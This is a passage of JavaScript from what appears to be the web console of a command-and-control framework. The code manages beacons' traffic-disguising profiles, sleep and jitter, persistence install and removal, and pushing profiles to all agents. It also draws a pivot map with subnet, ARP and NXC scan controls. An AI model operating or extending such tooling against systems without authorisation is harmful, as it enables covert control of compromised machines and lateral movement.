        html += tagList(prof.get_headers, "78,201,176");
      }
      if(prof.post_headers && prof.post_headers.length){
        html += '<div style="padding:4px 0 2px;font-size:10px;color:var(--text2);font-weight:600">POST Headers</div>';
        html += tagList(prof.post_headers, "78,201,176");
      }
      if(prof.metadata_config){
        const mc = prof.metadata_config;
        let mstr = (mc.transforms||[]).join(" → ");
        if(mc.prepend) mstr += ' prepend="'+mc.prepend+'"';
        if(mc.terminator) mstr += " → "+mc.terminator.type+(mc.terminator.name?" "+mc.terminator.name:"");
        if(mstr) html += tbl("Metadata", mstr);
      }
      if(prof.id_config){
        const ic = prof.id_config;
        let istr = (ic.transforms||[]).join(" → ");
        if(ic.terminator) istr += " → "+ic.terminator.type+(ic.terminator.name?" "+ic.terminator.name:"");
        if(istr) html += tbl("Beacon ID", istr);
      }
      html += '</div>';
      ap.innerHTML = html;
    } else {
      ap.innerHTML = '<div style="font-size:11px;color:var(--orange);padding:8px 0">'+ico("warn")+' No C2 profile active on this agent — using default random evasion headers</div>';
    }
  }
  // Show last raw HTTP request from this beacon (proof that profile is applied)
  const lr = info._last_request;
  if(lr && ap){
    const tbl = (label, val) => '<div style="display:flex;gap:6px;padding:2px 0;font-size:11px"><span style="color:var(--text2);min-width:90px">'+esc(label)+'</span><span style="color:var(--text);word-break:break-all;font-family:monospace">'+esc(String(val))+'</span></div>';
    let rhtml = '<div style="background:rgba(86,156,198,0.06);border:1px solid rgba(86,156,198,0.2);border-radius:6px;padding:10px 12px;margin-top:10px">';
    rhtml += '<div style="font-size:11px;font-weight:600;color:#569cd6;margin-bottom:6px">'+ico("antenna")+' Last Beacon HTTP Request</div>';
    rhtml += tbl("Path", lr.path);
    rhtml += tbl("User-Agent", lr.user_agent);
    rhtml += tbl("Time", lr.ts);
    if(lr.headers){
      const skip = new Set(["User-Agent","Content-Type"]);
      const extra = Object.entries(lr.headers).filter(([k])=>!skip.has(k));
      if(extra.length){
        rhtml += '<div style="padding:4px 0 2px;font-size:10px;color:var(--text2);font-weight:600">Custom Headers</div>';
        extra.forEach(([k,v])=>{ rhtml += tbl(k, v); });
      }
    }
    const profActive = info.c2_profile && info.c2_profile.active;
    const isProfilePath = lr.path && !lr.path.startsWith("/beacon") && !lr.path.startsWith("/api/beacon") && lr.path !== "/";
    const isProfileUA = lr.user_agent && lr.user_agent.includes("Slackbot") || (lr.user_agent && !["Mozilla","python-urllib"].some(s=>lr.user_agent.includes(s)));
    if(profActive && isProfilePath){
      rhtml += '<div style="margin-top:8px;padding:6px 10px;background:rgba(78,201,120,0.1);border:1px solid rgba(78,201,120,0.25);border-radius:4px;font-size:10px;color:#4ec978">'+ico("check")+' Profile is actively applied — beacon is using C2 profile URI <b>'+esc(lr.path)+'</b> instead of default paths</div>';
    } else if(profActive){
      rhtml += '<div style="margin-top:8px;padding:6px 10px;background:rgba(206,145,50,0.1);border:1px solid rgba(206,145,50,0.25);border-radius:4px;font-size:10px;color:#ce9132">'+ico("warn")+' Profile is configured but request path looks like a default — check if beacon received the profile</div>';
    }
    rhtml += '</div>';
    ap.innerHTML += rhtml;
  }
  // Populate server profile status
  api("/api/server/c2-profile/active").then(d => {
    const status = document.getElementById("cfg-profile-status");
    if(status){
      if(d.active){
        const cfg = d.config||{};
        const nGet = (cfg.http_get?.uris||[]).length;
        const nPost = (cfg.http_post?.uris||[]).length;
        let s = '<span style="color:var(--green)">'+ico("check")+' Ready to push</span>';
        if(cfg.useragent) s += ' — '+esc(cfg.useragent.substring(0,50));
        if(nGet||nPost) s += ' ('+nGet+' GET, '+nPost+' POST)';
        status.innerHTML = s;
      } else {
        status.innerHTML = '<span style="color:var(--text2)">No server profile saved — open the editor first</span>';
      }
    }
  }).catch(()=>{});
  // Populate library dropdown
  const sel = document.getElementById("cfg-profile-select");
  if(sel && typeof C2PE_LIBRARY !== "undefined"){
    C2PE_LIBRARY.forEach((p,i) => {
      const opt = document.createElement("option");
      opt.value = i;
      opt.textContent = p.icon+" "+p.name;
      sel.appendChild(opt);
    });
  }
}

function applySleepConfig(){
  const interval = document.getElementById("cfg-interval").value;
  const jitter = document.getElementById("cfg-jitter").value;
  quickCmd("sleep", interval+" "+jitter);
  toast("info","Beacon Config","Sleep set to "+interval+"s / jitter "+jitter+"%",3000);
}

function applyPersist(){
  const method = document.getElementById("cfg-persist-method").value;
  quickCmd("persist", method, "Persistence");
  toast("info","Persistence","Installing via "+method+"...",3000);
}

function removePersist(){
  const method = document.getElementById("cfg-persist-method").value;
  quickCmd("unpersist", method, "Unpersist");
  toast("warning","Persistence","Removing via "+method+"...",3000);
}

async function pushProfileToAgent(){
  if(!selectedAgent) return;
  const sel = document.getElementById("cfg-profile-select");
  const val = sel ? sel.value : "active";
  if(val === "active"){
    try{
      const check = await api("/api/server/c2-profile/active");
      if(!check.active){
        toast("warn","C2 Profile","No active profile — open the editor and save one first",4000);
        return;
      }
      const data = await api("/api/server/c2-profile/push",{
        method:"POST", body:JSON.stringify({agent_ids:[selectedAgent]})
      });
      if(data.error){ toast("err","C2 Profile",data.error,4000); return; }
      toast("ok","C2 Profile","Profile pushed to "+selectedAgent,3000);
    }catch(e){ toast("err","C2 Profile","Push failed: "+e.message,4000); }
  } else {
    const lib = typeof C2PE_LIBRARY !== "undefined" ? C2PE_LIBRARY : [];
    const profile = lib[parseInt(val)];
    if(!profile) return;
    try{
      const saveResp = await api("/api/server/c2-profile/save",{
        method:"POST", body:JSON.stringify({source: profile.source})
      });
      if(saveResp.error){ toast("err","C2 Profile",saveResp.error,4000); return; }
      const data = await api("/api/server/c2-profile/push",{
        method:"POST", body:JSON.stringify({agent_ids:[selectedAgent]})
      });
      toast("ok","C2 Profile","Pushed '"+profile.name+"' to "+selectedAgent,3000);
    }catch(e){ toast("err","C2 Profile","Push failed: "+e.message,4000); }
  }
}

async function pushProfileToAll(){
  try{
    const sel = document.getElementById("cfg-profile-select");
    const val = sel ? sel.value : "active";
    if(val !== "active"){
      const lib = typeof C2PE_LIBRARY !== "undefined" ? C2PE_LIBRARY : [];
      const profile = lib[parseInt(val)];
      if(profile){
        await api("/api/server/c2-profile/save",{
          method:"POST", body:JSON.stringify({source: profile.source})
        });
      }
    }
    const check = await api("/api/server/c2-profile/active");
    if(!check.active){
      toast("warn","C2 Profile","No active profile — save one first",4000);
      return;
    }
    if(!confirm("Push C2 profile to ALL connected agents?")) return;
    const data = await api("/api/server/c2-profile/push",{
      method:"POST", body:JSON.stringify({all:true})
    });
    if(data.error){ toast("err","C2 Profile",data.error,4000); return; }
    toast("ok","C2 Profile","Profile pushed to "+data.count+" agent(s)",3000);
  }catch(e){ toast("err","C2 Profile","Push failed: "+e.message,4000); }
}

// ── Log viewers ──
let logPollTimer = null;
let logFilter = "";

function renderLogEntries(entries, container){
  container.innerHTML = entries.map(e => {
    const ts = (e.ts||"").replace("T"," ").replace("Z","");
    return '<div class="log-entry">'
      + '<span class="log-ts">'+esc(ts)+'</span>'
      + '<span class="log-cat '+esc(e.cat||"")+'">'+esc(e.cat||"?")+'</span>'
      + (e.agent ? '<span class="log-agent">'+esc(e.agent)+'</span>' : '')
      + '<span class="log-msg">'+esc(e.msg||"")+'</span>'
      + '</div>';
  }).join("") || '<div style="color:var(--text2);padding:20px;text-align:center">No log entries yet</div>';
  container.scrollTop = container.scrollHeight;
}

function showServerLog(){
  const drawer = document.getElementById("srvlog-drawer");
  if(drawer.classList.contains("open")){ closeSrvLog(); return; }
  if(logPollTimer){ clearInterval(logPollTimer); logPollTimer=null; }
  logFilter = "";
  const ctrl = document.getElementById("srvlog-controls");
  ctrl.innerHTML = '<button class="active" onclick="setLogFilter(\'\')">All</button>'
    +'<button onclick="setLogFilter(\'REGISTER\')">Register</button>'
    +'<button onclick="setLogFilter(\'RECONNECT\')">Reconnect</button>'
    +'<button onclick="setLogFilter(\'TASK\')">Task</button>'
    +'<button onclick="setLogFilter(\'DISPATCH\')">Dispatch</button>'
    +'<button onclick="setLogFilter(\'RESULT\')">Result</button>'
    +'<button onclick="setLogFilter(\'DOWNLOAD\')">Download</button>'
    +'<button onclick="setLogFilter(\'STARTUP\')">Startup</button>'
    +'<span style="flex:1"></span>'
    +'<button title="Refresh" onclick="refreshServerLog()">'+ico("refresh")+'</button>';
  drawer.classList.add("open");
  refreshServerLog();
  logPollTimer = setInterval(refreshServerLog, 5000);
}

function closeSrvLog(){
  document.getElementById("srvlog-drawer").classList.remove("open");
  if(logPollTimer){ clearInterval(logPollTimer); logPollTimer=null; }
}

async function refreshServerLog(){
  const url = "/api/logs/server" + (logFilter ? "?cat="+logFilter : "");
  const entries = await api(url);
  const container = document.getElementById("srvlog-body");
  if(container) renderLogEntries(entries, container);
}

function setLogFilter(cat){
  logFilter = cat;
  document.querySelectorAll(".srvlog-controls button").forEach(b => {
    const isCat = (cat === "" && b.textContent === "All") ||
                  b.textContent.toUpperCase() === cat;
    b.classList.toggle("active", isCat);
  });
  refreshServerLog();
}

async function showAgentLog(){
  if(logPollTimer){ clearInterval(logPollTimer); logPollTimer=null; }
  if(!selectedAgent){
    toast("warn","Log","Select an agent first",3000);
    return;
  }
  const agentName = selectedAgent;
  openPanel("Agent Log: " + agentName, `
    <div class="log-controls">
      <span style="color:var(--green);font-weight:700;font-size:12px">` + esc(agentName) + `</span>
      <span style="flex:1"></span>
      <button onclick="refreshAgentLog()">${ico('refresh')} Refresh</button>
    </div>
    <div id="log-entries" style="flex:1;overflow-y:auto;min-height:0"></div>
  `);
  refreshAgentLog();
  logPollTimer = setInterval(refreshAgentLog, 5000);
}

async function refreshAgentLog(){
  if(!selectedAgent) return;
  const entries = await api("/api/logs/agent/"+selectedAgent);
  const container = document.getElementById("log-entries");
  if(container) renderLogEntries(entries, container);
}

// ── Pivot map ──
// The logo the team-server node is drawn with. One Image for the whole
// page, requested once; the header's <img> already has it in cache.
const PIVOT_LOGO = new Image();
PIVOT_LOGO.src = "/logo.gif";
let pivotScanData = {};
let pivotNodes = [];
let pivotDrag = null;
let pivotPan = {x:0, y:0};
let pivotPanStart = null;
let pivotZoom = 1;
let pivotAnimId = null;
let pivotTime = 0;
let pivotDidDrag = false;

if(!CanvasRenderingContext2D.prototype.roundRect){
  CanvasRenderingContext2D.prototype.roundRect = function(x,y,w,h,r){
    r = Math.min(r||0, w/2, h/2);
    this.moveTo(x+r, y);
    this.lineTo(x+w-r, y);
    this.arcTo(x+w, y, x+w, y+r, r);
    this.lineTo(x+w, y+h-r);
    this.arcTo(x+w, y+h, x+w-r, y+h, r);
    this.lineTo(x+r, y+h);
    this.arcTo(x, y+h, x, y+h-r, r);
    this.lineTo(x, y+r);
    this.arcTo(x, y, x+r, y, r);
    this.closePath();
  };
}

async function showPivotMap(){
  if(!selectedAgent) return;
  pivotZoom = 1;
  pivotPan = {x:0, y:0};
  const info = await api("/api/agents/"+selectedAgent);
  const allAgents = await api("/api/agents");

  if(!pivotScanData[selectedAgent]){
    const stored = await api("/api/agents/"+selectedAgent+"/scan");
    if(stored && stored.length) pivotScanData[selectedAgent] = stored;
  }

  openPanel("Pivot Map", `
    <div class="pivot-controls">
      <button onclick="runNetScan()">${ico('search')} Scan Subnet</button>
      <button onclick="runArpScan()">${ico('clipboard')} ARP Table</button>
      <button onclick="showNxcMenu(this)">${ico('swords')} NXC Scan</button>
      <button onclick="refreshPivotMap()">${ico('refresh')} Refresh</button>
      <span style="flex:1"></span>
      <button onclick="pivotZoomIn()" title="Zoom in">${ico('plus')}</button>
      <button onclick="pivotFitAll()" title="Fit all">${ico('fit')}</button>
      <button onclick="pivotZoomOut()" title="Zoom out">${ico('minus')}</button>
      <a href="https://benjitrapp.github.io/raccoon-route/" target="_blank" rel="noopener" style="padding:5px 12px;background:var(--surface2);color:var(--text2);border:1px solid var(--border);border-radius:4px;font-size:11px;text-decoration:none;display:flex;align-items:center;gap:4px;transition:all 0.15s" onmouseover="this.style.borderColor='var(--red-dim)';this.style.color='var(--red)'" onmouseout="this.style.borderColor='';this.style.color=''">${ico('book')} Raccoon Route</a>
    </div>
    <div class="pivot-legend">
      <span><span class="dot" style="background:var(--red);box-shadow:0 0 6px var(--red)"></span> C2 Server</span>
      <span><span class="dot" style="background:var(--green);box-shadow:0 0 6px var(--green)"></span> Beacon</span>
      <span><span class="dot" style="background:#FFD700;box-shadow:0 0 6px #FFD700"></span> Selected</span>
      <span><span class="dot" style="background:#5588cc"></span> Discovered</span>
      <span><span class="dot" style="background:#555"></span> Offline</span>
      <span style="margin-left:auto;color:var(--text2);font-size:10px" id="pivot-zoom-label">100%</span>
    </div>
    <div style="position:relative;flex:1;min-height:0">
      <canvas class="pivot-canvas" id="pivot-canvas" width="800" height="500"></canvas>
      <div id="pivot-tooltip-wrap" style="position:absolute;top:0;left:0;width:100%;height:100%;pointer-events:none;z-index:10"></div>
    </div>
  `, "pivot");

  buildPivotGraph(info, allAgents);
  setTimeout(pivotFitAll, 50);
}

function buildPivotGraph(currentInfo, allAgents){
  pivotNodes = [];
  const cx = 400, cy = 250;

  pivotNodes.push({
    id: "c2-server", type: "c2", x: cx, y: 60,
    label: "C2 Server", sub: window.location.host,
    color: "#ff1a1a", glow: "rgba(255,26,26,0.5)"
  });

  const agentOnline = allAgents.filter(a => a.status !== "offline");
  const agentOffline = allAgents.filter(a => a.status === "offline");
  const totalAgents = allAgents.length;
  const angleStep = totalAgents > 0 ? (Math.PI * 0.8) / Math.max(totalAgents, 1) : 0;
  const startAngle = Math.PI * 0.1;

  allAgents.forEach((a, i) => {
    const angle = startAngle + angleStep * i;
    const radius = 160;
    const x = cx + Math.cos(angle + Math.PI/2) * radius * 1.5;
    const y = 60 + Math.sin(angle + Math.PI/2) * radius + 40;
    const isSelected = a.agent_id === selectedAgent;
    const isOnline = a.status !== "offline";
    let col = isSelected ? "#FFD700" : (isOnline ? "#33ff33" : "#555");
    let glow = isSelected ? "rgba(255,215,0,0.5)" : (isOnline ? "rgba(51,255,51,0.4)" : "none");
    const ips = (a.local_ips || currentInfo.local_ips || []).join(", ");
    pivotNodes.push({
      id: a.agent_id, type: "beacon", x, y,
      label: a.agent_id,
      sub: (a.user||"?")+"@"+(a.hostname||"?") + (ips ? "\n"+ips : ""),
      color: col, glow, status: a.status,
      link: "c2-server"
    });
  });

  const scanKey = selectedAgent || "";
  const scanResults = pivotScanData[scanKey] || [];
  const agentIps = new Set();
  allAgents.forEach(a => (a.local_ips||[]).forEach(ip => agentIps.add(ip)));

  const discovered = scanResults.filter(h => !agentIps.has(h.ip));
  if(discovered.length > 0){
    const beaconNode = pivotNodes.find(n => n.id === selectedAgent);
    const bx = beaconNode ? beaconNode.x : cx;
    const by = beaconNode ? beaconNode.y : cy;

    const boxPad = 35;
    const nodeSpacing = 80;
    const cols = Math.min(discovered.length, 4);
    const rows = Math.ceil(discovered.length / cols);
    const boxW = cols * nodeSpacing + boxPad * 2;
    const boxH = rows * nodeSpacing + boxPad * 2 + 24;
    const boxX = bx - boxW / 2;
    const boxY = by + 70;

    const subnet = discovered[0].ip.split(".").slice(0,3).join(".")+".0/24";
    pivotNodes.push({
      id: "subnet-"+scanKey, type: "subnet",
      x: boxX, y: boxY, w: boxW, h: boxH,
      label: subnet, beaconId: selectedAgent
    });

    discovered.forEach((h, i) => {
      const col = i % cols;
      const row = Math.floor(i / cols);
      const x = boxX + boxPad + col * nodeSpacing + nodeSpacing / 2;
      const y = boxY + boxPad + 24 + row * nodeSpacing + nodeSpacing / 2;
      const hasServices = h.ports && h.ports.length > 0;
      const hasOS = !!h.os_guess;
      let nodeColor = "#5588cc";
      if(hasOS && h.os_guess.includes("Windows")) nodeColor = "#4499dd";
      else if(hasOS && h.os_guess.includes("Linux")) nodeColor = "#55bb55";
      else if(hasOS && (h.os_guess.includes("macOS")||h.os_guess.includes("Apple"))) nodeColor = "#aaaaaa";
      else if(hasOS && h.os_guess.includes("Network")) nodeColor = "#dd8833";
      else if(hasOS && h.os_guess.includes("NAS")) nodeColor = "#bb66cc";
      const shortLabel = h.hostname ? h.hostname.split(".")[0] : h.ip.split(".").slice(2).join(".");
      pivotNodes.push({
        id: "host-"+h.ip, type: "host", x, y,
        label: shortLabel,
        sub: h.vendor || "",
        color: nodeColor, glow: nodeColor.replace(")", ",0.3)").replace("rgb","rgba"),
        link: selectedAgent,
        hostData: h
      });
    });
  }

  drawPivotCanvas();
}

function startPivotAnim(){
  if(pivotAnimId) return;
  function loop(ts){
    pivotTime = ts;
    drawPivotFrame();
    pivotAnimId = requestAnimationFrame(loop);
  }
  pivotAnimId = requestAnimationFrame(loop);
}

function stopPivotAnim(){
  if(pivotAnimId){ cancelAnimationFrame(pivotAnimId); pivotAnimId=null; }
}

function drawPivotCanvas(){
  startPivotAnim();
}

function drawPivotFrame(){
  const canvas = document.getElementById("pivot-canvas");
  if(!canvas){ stopPivotAnim(); return; }
  if(!canvas.offsetParent){ stopPivotAnim(); return; }
  const par = canvas.parentElement;
  const w = par.clientWidth || 800;
  const h = par.clientHeight || 400;
  if(canvas.width !== w) canvas.width = w;
  if(canvas.height !== h) canvas.height = h;
  const ctx = canvas.getContext("2d");
  ctx.clearRect(0, 0, canvas.width, canvas.height);
  ctx.save();
  ctx.translate(pivotPan.x, pivotPan.y);
  ctx.scale(pivotZoom, pivotZoom);
  const t = pivotTime * 0.001;
  const mono = getComputedStyle(document.body).getPropertyValue("--mono");
  const sans = getComputedStyle(document.body).getPropertyValue("--sans");

  const edges = [];
  const subnetBeacons = new Set();
  pivotNodes.filter(n => n.type === "subnet").forEach(sn => subnetBeacons.add(sn.beaconId));

  pivotNodes.forEach(n => {
    if(!n.link) return;
    if(n.type === "host" && subnetBeacons.has(n.link)) return;
    const parent = pivotNodes.find(p => p.id === n.link);
    if(!parent) return;
    edges.push({from:parent, to:n, node:n});
  });

  pivotNodes.filter(n => n.type === "subnet").forEach(sn => {
    const beacon = pivotNodes.find(p => p.id === sn.beaconId);
    if(!beacon) return;
    const toX = sn.x + sn.w / 2;
    const toY = sn.y;
    edges.push({from:beacon, to:{x:toX, y:toY}, node:{type:"subnet-link", status:"online"}});
  });

  edges.forEach(e => {
    const n = e.node;
    const x1=e.from.x, y1=e.from.y, x2=e.to.x, y2=e.to.y;
    const offline = n.status === "offline";
    const isHost = n.type === "host" || n.type === "subnet-link";
    const lineColor = offline ? "rgba(85,85,85,0.4)" : (isHost ? "rgba(85,136,204,0.7)" : "rgba(255,26,26,0.8)");
    const glowColor = offline ? "transparent" : (isHost ? "rgba(85,136,204,0.25)" : "rgba(255,26,26,0.3)");
    const dashOff = t * (isHost ? 30 : 50);

    if(!offline){
      ctx.save();
      ctx.beginPath();
      ctx.moveTo(x1, y1);
      ctx.lineTo(x2, y2);
      ctx.strokeStyle = glowColor;
      ctx.lineWidth = 10;
      ctx.lineCap = "round";
      ctx.shadowColor = glowColor;
      ctx.shadowBlur = 18;
      ctx.setLineDash([]);
      ctx.stroke();
      ctx.restore();
    }

    ctx.save();
    ctx.beginPath();
    ctx.moveTo(x1, y1);
    ctx.lineTo(x2, y2);
    ctx.strokeStyle = lineColor;
    ctx.lineWidth = offline ? 1 : (isHost ? 2 : 2.5);
    ctx.lineCap = "round";
    if(isHost){
      ctx.setLineDash([6, 6]);
      ctx.lineDashOffset = -dashOff;
    } else {
      ctx.setLineDash([]);
    }
    ctx.stroke();
    ctx.restore();

    if(!offline){
      ctx.save();
      ctx.beginPath();
      ctx.moveTo(x1, y1);
      ctx.lineTo(x2, y2);
      ctx.strokeStyle = offline ? "transparent" : "rgba(255,255,255,0.15)";
      ctx.lineWidth = isHost ? 1 : 1.2;
      ctx.lineCap = "round";
      ctx.setLineDash([2, 12]);
      ctx.lineDashOffset = -dashOff * 1.5;
      ctx.stroke();
      ctx.restore();
    }

    if(!offline){
      const dx = x2-x1, dy = y2-y1;
      const len = Math.sqrt(dx*dx+dy*dy);
      if(len < 10) return;
      const nx = dx/len, ny = dy/len;
      const speed = isHost ? 0.3 : 0.5;
      const packetCount = isHost ? 1 : 2;
      const pktColor = isHost ? "rgba(85,136,204,0.9)" : "rgba(255,100,100,0.95)";
      const pktGlow = isHost ? "rgba(85,136,204,0.5)" : "rgba(255,26,26,0.6)";
      for(let p=0; p<packetCount; p++){
        const phase = (t * speed + p * (1.0/packetCount)) % 1.0;
        const px = x1 + dx * phase;
        const py = y1 + dy * phase;
        ctx.save();
        ctx.shadowColor = pktGlow;
        ctx.shadowBlur = 8;
        ctx.beginPath();
        ctx.arc(px, py, 3, 0, Math.PI*2);
        ctx.fillStyle = pktColor;
        ctx.fill();
        ctx.restore();
      }
    }
  });

  // ── Subnet boxes ──
  pivotNodes.filter(n => n.type === "subnet").forEach(sn => {
    const bx = sn.x, by = sn.y, bw = sn.w, bh = sn.h;
    const dashOff = t * 20;

    ctx.save();
    ctx.shadowColor = "rgba(85,136,204,0.2)";
    ctx.shadowBlur = 20;
    ctx.fillStyle = "rgba(10,18,35,0.55)";
    ctx.beginPath();
    ctx.roundRect(bx, by, bw, bh, 10);
    ctx.fill();
    ctx.restore();

    ctx.save();
    ctx.strokeStyle = "rgba(85,136,204,0.5)";
    ctx.lineWidth = 1.5;
    ctx.setLineDash([8, 5]);
    ctx.lineDashOffset = -dashOff;
    ctx.beginPath();
    ctx.roundRect(bx, by, bw, bh, 10);
    ctx.stroke();
    ctx.restore();

    ctx.save();
    ctx.strokeStyle = "rgba(85,136,204,0.15)";
    ctx.lineWidth = 4;
    ctx.setLineDash([]);
    ctx.shadowColor = "rgba(85,136,204,0.15)";
    ctx.shadowBlur = 12;
    ctx.beginPath();
    ctx.roundRect(bx, by, bw, bh, 10);
    ctx.stroke();
    ctx.restore();

    ctx.font = "bold 10px " + sans;
    ctx.fillStyle = "rgba(85,136,204,0.8)";
    ctx.textAlign = "left";
    pivotDrawGlobe(ctx, bx + 16, by + 10, 5.5);
    ctx.fillText(sn.label, bx + 27, by + 14);

    const hostCount = pivotNodes.filter(n => n.type === "host" && n.link === sn.beaconId).length;
    ctx.font = "9px " + mono;
    ctx.fillStyle = "rgba(85,136,204,0.5)";
    ctx.textAlign = "right";
    ctx.fillText(hostCount + " device" + (hostCount !== 1 ? "s" : ""), bx + bw - 10, by + 14);
  });

  // ── Nodes ──
  pivotNodes.forEach(n => {
    if(n.type === "subnet") return;
    const r = n.type === "c2" ? 22 : (n.type === "beacon" ? 18 : 12);
    const pulse = 1 + Math.sin(t * 2) * 0.08;
    const rr = n.type === "host" ? r : r * pulse;

    if(n.glow && n.glow !== "none"){
      ctx.save();
      const grad = ctx.createRadialGradient(n.x, n.y, rr*0.5, n.x, n.y, rr*2.2);
      grad.addColorStop(0, n.glow);
      grad.addColorStop(1, "transparent");
      ctx.beginPath();
      ctx.arc(n.x, n.y, rr*2.2, 0, Math.PI*2);
      ctx.fillStyle = grad;
      ctx.fill();
      ctx.restore();
    }

    ctx.save();
    ctx.shadowColor = n.glow || "transparent";
    ctx.shadowBlur = 12;
    ctx.beginPath();
    ctx.arc(n.x, n.y, rr, 0, Math.PI*2);
    ctx.fillStyle = n.color;
    ctx.fill();
    ctx.shadowBlur = 0;
    ctx.restore();

    ctx.beginPath();
    ctx.arc(n.x, n.y, rr, 0, Math.PI*2);
    ctx.strokeStyle = "rgba(255,255,255,0.2)";
    ctx.lineWidth = 1.5;
    ctx.stroke();

    if(n.type === "c2"){
      // The team server wears the project's own logo: the same
      // /logo.gif the header serves, and no second asset. drawImage
      // takes whatever frame the <img> is showing and this map repaints
      // on every animation frame, so the eyes blink here too.
      //
      // `contain` and not `cover`, for the reason the header's own rule
      // gives at length: the beret is at the very top of the artwork and
      // the hands and the USB stick at the very bottom, which is what it
      // was chosen for.
      //
      // The box is 2.1 radii and not 2, which sounds like overflow and is
      // not. Measured on static/logo.gif: the frame is 443x394 and the
      // ink inside it spans 387x383 -- 87% of the width, 97% of the
      // height -- so a `contain` fit to the circle's own 2r box leaves
      // the drawing at 78% of the disc and swimming in it. At 2.1r the
      // ink spans 1.83r across and 1.82r down, inside the circle both
      // ways, and what hangs past the disc is the artwork's transparent
      // margin. A ring of the node's red stays visible all round, which
      // is what the legend reads C2 Server by.
      if(PIVOT_LOGO.complete && PIVOT_LOGO.naturalWidth){
        const box = rr * 2.1;
        const fit = Math.min(box / PIVOT_LOGO.naturalWidth,
                             box / PIVOT_LOGO.naturalHeight);
        const lw = PIVOT_LOGO.naturalWidth * fit;
        const lh = PIVOT_LOGO.naturalHeight * fit;
        ctx.drawImage(PIVOT_LOGO, n.x - lw / 2, n.y - lh / 2, lw, lh);
      } else {
        // The first frames before it has decoded, and every frame if it
        // never does -- a served file can 404. The mask is drawn, so the
        // node is never a blank disc.
        ctx.fillStyle = "#fff";
        pivotDrawMask(ctx, n.x, n.y, 8);
      }
    } else if(n.type === "beacon"){
      ctx.font = "bold 10px " + mono;
      ctx.fillStyle = "#000";
      ctx.textAlign = "center";
      ctx.fillText("B", n.x, n.y + 4);
    } else {
      ctx.font = "9px " + mono;
      ctx.fillStyle = "#fff";
      ctx.textAlign = "center";
      ctx.fillText("H", n.x, n.y + 3);
    }

    ctx.font = (n.type === "host" ? "10px " : "bold 11px ") + sans;
    ctx.fillStyle = n.color;
    ctx.textAlign = "center";
    if(n.type !== "host"){
      ctx.shadowColor = n.color;
      ctx.shadowBlur = 6;
    }
    ctx.fillText(n.label, n.x, n.y + rr + 12);
    ctx.shadowBlur = 0;

    if(n.sub){
      ctx.font = "9px " + mono;
      ctx.fillStyle = "rgba(208,212,220,0.5)";
      const subLines = n.sub.split("\n");
      subLines.forEach((line, i) => {
        ctx.fillText(line, n.x, n.y + rr + 23 + i * 11);
      });
    }
  });

  ctx.restore();

  if(!canvas._eventsAttached){
    canvas._eventsAttached = true;
    canvas.addEventListener("mousedown", pivotMouseDown);
    canvas.addEventListener("mousemove", pivotMouseMove);
    canvas.addEventListener("mouseup", pivotMouseUp);
    canvas.addEventListener("mouseleave", pivotMouseUp);
    canvas.addEventListener("wheel", pivotWheel, {passive:false});
    canvas.addEventListener("click", pivotClick);
  }
}

function pivotScreenToWorld(sx, sy){
  return { x: (sx - pivotPan.x) / pivotZoom, y: (sy - pivotPan.y) / pivotZoom };
}

// The map is a canvas, so the sprite the rest of the page draws from is
// of no use here: these two are the same drawings made with 2D calls.
// They replace a globe emoji on the subnet box and a raccoon emoji on the
// team-server node, which were painted by the host's emoji font in its own
// colours and at its own weight -- the one thing a map coloured by node
// type cannot afford.

/** A meridian ring, in the current strokeStyle. */
function pivotDrawGlobe(ctx, cx, cy, r){
  ctx.save();
  ctx.lineWidth = 1;
  ctx.strokeStyle = ctx.fillStyle;
  ctx.beginPath();
  ctx.arc(cx, cy, r, 0, Math.PI*2);
  ctx.moveTo(cx - r, cy);
  ctx.lineTo(cx + r, cy);
  ctx.stroke();
  ctx.beginPath();
  ctx.ellipse(cx, cy, r*0.45, r, 0, 0, Math.PI*2);
  ctx.stroke();
  ctx.restore();
}

/** The raccoon's mask: the band across the eyes, and the eyes. Filled in
 *  the current fillStyle, so it takes the node's own white. */
function pivotDrawMask(ctx, cx, cy, w){
  const h = w * 0.52;
  ctx.save();
  ctx.beginPath();
  ctx.moveTo(cx - w, cy - h*0.9);
  ctx.quadraticCurveTo(cx, cy - h*1.9, cx + w, cy - h*0.9);
  ctx.quadraticCurveTo(cx + w*0.55, cy + h*1.1, cx, cy + h*0.5);
  ctx.quadraticCurveTo(cx - w*0.55, cy + h*1.1, cx - w, cy - h*0.9);
  ctx.closePath();
  ctx.fill();
  ctx.restore();
  ctx.save();
  ctx.fillStyle = "rgba(10,13,20,0.9)";
  [-1, 1].forEach(side => {
    ctx.beginPath();
    ctx.ellipse(cx + side*w*0.42, cy - h*0.35, w*0.2, h*0.34, 0, 0, Math.PI*2);
    ctx.fill();
  });
  ctx.restore();
}

function pivotMouseDown(e){
  pivotDidDrag = false;
  const canvas = e.target;
  const rect = canvas.getBoundingClientRect();
  const sx = e.clientX - rect.left;
  const sy = e.clientY - rect.top;
  const w = pivotScreenToWorld(sx, sy);

  for(const n of pivotNodes){
    if(n.type === "subnet") continue;
    const dx = w.x - n.x, dy = w.y - n.y;
    const hitR = 600 / (pivotZoom * pivotZoom);
    if(dx*dx + dy*dy < hitR){
      pivotDrag = {node: n, offX: dx, offY: dy};
      canvas.style.cursor = "grabbing";
      return;
    }
  }
  pivotPanStart = {x: e.clientX - pivotPan.x, y: e.clientY - pivotPan.y};
  canvas.style.cursor = "grabbing";
}

function pivotMouseMove(e){
  pivotDidDrag = true;
  const canvas = e.target;
  const rect = canvas.getBoundingClientRect();
  if(pivotDrag){
    const sx = e.clientX - rect.left;
    const sy = e.clientY - rect.top;
    pivotDrag.node.x = (sx - pivotPan.x) / pivotZoom - pivotDrag.offX;
    pivotDrag.node.y = (sy - pivotPan.y) / pivotZoom - pivotDrag.offY;
  } else if(pivotPanStart){
    pivotPan.x = e.clientX - pivotPanStart.x;
    pivotPan.y = e.clientY - pivotPanStart.y;
  }
}

function pivotMouseUp(e){
  pivotDrag = null;
  pivotPanStart = null;
  if(e.target.tagName === "CANVAS") e.target.style.cursor = "grab";
}

function pivotClick(e){
  if(pivotDidDrag) return;
  const canvas = e.target;
  const rect = canvas.getBoundingClientRect();
  const sx = e.clientX - rect.left;
  const sy = e.clientY - rect.top;
  const w = pivotScreenToWorld(sx, sy);

  for(const n of pivotNodes){
    if(n.type === "subnet") continue;
    const dx = w.x - n.x, dy = w.y - n.y;
    if(dx*dx + dy*dy < 400){
      showNodeTooltip(n, e.clientX, e.clientY);
      return;
    }
  }
  dismissTooltip();
}

function dismissTooltip(){
  const wrap = document.getElementById("pivot-tooltip-wrap");
  if(wrap) wrap.innerHTML = "";
}

function showNodeTooltip(node, mx, my){
